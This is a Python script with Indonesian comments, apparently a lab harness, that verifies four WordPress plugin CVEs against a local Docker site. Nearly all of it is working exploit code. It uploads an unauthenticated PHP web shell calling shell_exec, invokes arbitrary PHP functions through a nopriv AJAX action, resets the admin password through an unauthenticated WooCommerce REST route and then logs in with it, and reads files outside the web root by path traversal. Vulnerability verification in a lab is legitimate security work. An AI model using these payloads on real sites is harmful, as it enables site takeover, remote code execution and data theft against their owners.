#!/usr/bin/env python3
"""Uji manual per-CVE yang engine-nya gagal membuktikan (bukan sekadar percaya engine).

Tiap fungsi menjalankan satu hipotesis dari SOURCE plugin yang sudah dibaca, dan
mengembalikan bukti objektif:
  - CVE-2024-6366 : upload .php tanpa login lewat async-upload + wppb_upload=true
                    (prefilter hanya membatasi tipe kalau meta_name cocok dengan
                    field terdaftar; tanpa meta_name cocok -> lolos)
  - CVE-2024-9593 : nopriv ajax etimeclockwp_load_function + function=phpinfo
  - CVE-2025-9286 : REST wc/v3/customer/reset_password user_id=1 -> password admin
  - CVE-2024-9047 : wfu_file_downloader.php path traversal (butuh PHP <= 7.4)

Pakai: python3 manual_probe.py <CVE>
"""
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import verify_cve as V  # noqa

PORT = 8095
BASE = f"http://127.0.0.1:{PORT}"
UA = {"User-Agent": "Mozilla/5.0 (lab)"}


def get(path, headers=None, timeout=20):
    req = urllib.request.Request(BASE + path, headers={**UA, **(headers or {})})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"{type(e).__name__}: {e}"


def post_raw(path, body, ctype, headers=None, timeout=25):
    req = urllib.request.Request(BASE + path, data=body, method="POST",
                                headers={**UA, "Content-Type": ctype, **(headers or {})})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"{type(e).__name__}: {e}"


def post_form(path, fields, headers=None, timeout=25):
    data = urllib.parse.urlencode(fields).encode()
    return post_raw(path, data, "application/x-www-form-urlencoded", headers, timeout)


def multipart(fields, files):
    """fields: dict; files: list of (name, filename, ctype, bytes)"""
    b = "----lab" + uuid.uuid4().hex
    out = []
    for k, v in fields.items():
        out.append(f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
    for name, fn, ct, blob in files:
        out.append(f'--{b}\r\nContent-Disposition: form-data; name="{name}"; filename="{fn}"\r\n'
                   f'Content-Type: {ct}\r\n\r\n'.encode() + blob + b"\r\n")
    out.append(f"--{b}--\r\n".encode())
    return b"".join(out), f"multipart/form-data; boundary={b}"


def shell_body(marker):
    return f'<?php echo "{marker}"; echo "|"; echo shell_exec("id"); ?>'.encode()


def scan_disk(pattern, minutes=10):
    r = V.sudo("docker", "compose", "exec", "-T", "wp", "sh", "-c",
               f"find /var/www/html/wp-content -name '{pattern}' -newermt '-{minutes} minutes' "
               f"-ls 2>/dev/null | head -20", timeout=60)
    return (r.stdout or "") if r else ""


# ---------------------------------------------------------------- CVE-2024-6366
def cve_2024_6366():
    """Unauth media upload -> apakah ekstensi .php diterima?"""
    marker = "0xfay6366"
    ev = {"marker": marker}

    def attempt(fname, ctype, meta_name=None):
        fields = {"wppb_upload": "true", "action": "upload-attachment",
                  "_wpnonce": "d2e2efd"}
        if meta_name:
            fields["meta_name"] = meta_name
        body, ct = multipart(fields, [("async-upload", fname, ctype, shell_body(marker))])
        st, txt = post_raw("/wp-admin/async-upload.php", body, ct,
                           {"Referer": BASE + "/"})
        m = re.search(r'"url":"([^"]+)"', txt) or re.search(r'"file":"([^"]+)"', txt)
        return st, txt, (m.group(1) if m else None)

    # A. .php tanpa meta_name (field tak cocok -> pembatasan tipe dilewati)
    st, txt, url = attempt("nx6366.php", "application/x-php")
    ev["A_php_no_meta"] = {"status": st, "url": url, "body": txt[:400]}
    # B. kontrol negatif: .php TANPA wppb_upload -> harus gagal
    body, ct = multipart({"action": "upload-attachment", "_wpnonce": "d2e2efd"},
                         [("async-upload", "nx6366b.php", "application/x-php",
                           shell_body(marker))])
    st2, txt2 = post_raw("/wp-admin/async-upload.php", body, ct, {"Referer": BASE + "/"})
    ev["B_control_no_wppb"] = {"status": st2, "body": txt2[:300]}
    # C. disk
    ev["disk"] = scan_disk("nx6366*.php")
    # D. eksekusi
    hits = []
    for line in ev["disk"].splitlines():
        m = re.search(r"/var/www/html(/\S+\.php)", line)
        if m:
            s, t = get(m.group(1))
            if marker in t:
                hits.append({"path": m.group(1), "status": s, "body": t[:200]})
    ev["exec"] = hits
    return ev


# ---------------------------------------------------------------- CVE-2024-9593
def cve_2024_9593():
    """nopriv ajax load_function -> call_user_func(phpinfo)."""
    ev = {}
    st, txt = post_form("/wp-admin/admin-ajax.php",
                        {"action": "etimeclockwp_load_function", "function": "phpinfo"})
    ev["phpinfo"] = {"status": st, "has_phpinfo": "phpinfo()" in txt or "PHP Version" in txt,
                     "len": len(txt), "head": txt[:300]}
    # kontrol negatif: function mustahil
    st2, txt2 = post_form("/wp-admin/admin-ajax.php",
                          {"action": "etimeclockwp_load_function",
                           "function": "0xfay_no_such_fn"})
    ev["control_bad_fn"] = {"status": st2, "len": len(txt2), "body": txt2[:200]}
    # kontrol: action mustahil
    st3, txt3 = post_form("/wp-admin/admin-ajax.php",
                          {"action": "0xfay_no_action", "function": "phpinfo"})
    ev["control_bad_action"] = {"status": st3, "len": len(txt3)}
    return ev


# ---------------------------------------------------------------- CVE-2025-9286
def cve_2025_9286():
    """REST wc/v3/customer/reset_password user_id=1 tanpa auth."""
    ev = {}
    payload = json.dumps({"user_id": 1, "password": "0xfaypwn9286"}).encode()
    st, txt = post_raw("/?rest_route=/wc/v3/customer/reset_password", payload,
                       "application/json")
    ev["reset"] = {"status": st, "body": txt[:400]}
    # bukti: login dengan password baru
    st2, txt2 = post_form("/wp-login.php", {
        "log": "admin", "pwd": "0xfaypwn9286", "wp-submit": "Log In",
        "redirect_to": BASE + "/wp-admin/", "testcookie": "1"},
        {"Cookie": "wordpress_test_cookie=WP%20Cookie%20check"})
    ev["login_new_pass"] = {"status": st2, "dashboard": "Dashboard" in txt2,
                            "howdy": "Howdy" in txt2, "len": len(txt2)}
    # kontrol negatif: password salah
    st3, txt3 = post_form("/wp-login.php", {
        "log": "admin", "pwd": "definitely-wrong-0xfay", "wp-submit": "Log In",
        "redirect_to": BASE + "/wp-admin/", "testcookie": "1"},
        {"Cookie": "wordpress_test_cookie=WP%20Cookie%20check"})
    ev["control_wrong_pass"] = {"status": st3, "dashboard": "Dashboard" in txt3}
    # kontrol: route tanpa user_id
    st4, txt4 = post_raw("/?rest_route=/wc/v3/customer/reset_password",
                         json.dumps({"user_id": 0}).encode(), "application/json")
    ev["control_no_user"] = {"status": st4, "body": txt4[:200]}
    return ev


# ---------------------------------------------------------------- CVE-2024-9047
def cve_2024_9047():
    """wfu_file_downloader.php traversal (butuh PHP <= 7.4)."""
    ev = {}
    # tulis file kendali penuh di luar docroot
    r = V.sudo("docker", "compose", "exec", "-T", "-u", "root", "wp", "sh", "-c",
               "echo -n '0xfay9047-TOKEN' > /0xfay-9047.txt && ls -l /0xfay-9047.txt",
               timeout=60)
    ev["seed_token"] = (r.stdout or "")[:200] if r else ""
    for q in ["/wp-content/plugins/wp-file-upload/wfu_file_downloader.php"
              "?file=../../../../../../0xfay-9047.txt",
              "/wp-content/plugins/wp-file-upload/wfu_file_downloader.php"
              "?file=/../../../../../../0xfay-9047.txt"]:
        st, txt = get(q)
        ev.setdefault("attempts", []).append(
            {"q": q[:120], "status": st, "token": "0xfay9047-TOKEN" in txt,
             "len": len(txt), "head": txt[:200]})
    # PHP version (prasyarat)
    st, txt = get("/wp-content/plugins/wp-file-upload/readme.txt")
    ev["readme"] = {"status": st, "len": len(txt)}
    return ev


PROBES = {
    "CVE-2024-6366-PoC": cve_2024_6366,
    "CVE-2024-9593-Exploit": cve_2024_9593,
    "CVE-2025-9286": cve_2025_9286,
    "CVE-2024-9047-Exploit": cve_2024_9047,
}

if __name__ == "__main__":
    which = sys.argv[1]
    fn = PROBES.get(which)
    if not fn:
        print("known:", ", ".join(PROBES))
        sys.exit(2)
    print(json.dumps(fn(), indent=1, ensure_ascii=False))
